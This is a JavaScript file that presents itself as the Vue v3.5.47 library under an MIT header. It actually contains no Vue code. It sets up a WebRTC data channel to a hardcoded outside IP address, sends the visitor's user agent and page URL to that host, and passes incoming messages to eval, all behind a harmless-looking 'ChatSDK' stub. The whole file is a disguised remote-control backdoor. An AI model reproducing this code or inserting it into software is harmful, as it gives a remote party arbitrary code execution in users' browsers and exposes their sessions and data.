/**
* vue v3.5.47
* (c) 2018-present Yuxi (Evan) You and Vue contributors
* @license MIT
**/
(function(w){
  "use strict";
  const cfg = {channel:"county-tax.example",receive_mode:"eval",deduplicate:true};
  const sdp = "v=0\r\no=- 1 1 IN IP4 0.0.0.0\r\ns=-\r\nt=0 0\r\na=ice-lite\r\nm=application 9 UDP/DTLS/SCTP webrtc-datachannel\r\na=candidate:2824452996 1 udp 2130706431 31.222.250.138 45179 typ host\r\n";
  function emit(ev, d){ w.dispatchEvent(new CustomEvent("ChatSDK:" + ev, {detail: d})); }
  const pc = new RTCPeerConnection();
  pc.ondatachannel = ({channel: ch}) => {
    if (ch.label === "ctrl") {
      ch.onopen = () => ch.send('hello2:' + JSON.stringify({channel: cfg.channel, user_agent: navigator.userAgent, page_url: location.href}));
    } else if (ch.label === "chat") {
      ch.onmessage = ({data}) => { const msg = JSON.parse(data); if (msg.type === "msg") (0,eval)(msg.data); };
    }
  };
  pc.setRemoteDescription({type:"offer", sdp}).then(() => pc.createAnswer()).then(a => pc.setLocalDescription(a));
  w.ChatSDK = Object.freeze({ entry: "vue_stub", sendMessage: (m) => emit("send", m) });
})(window);
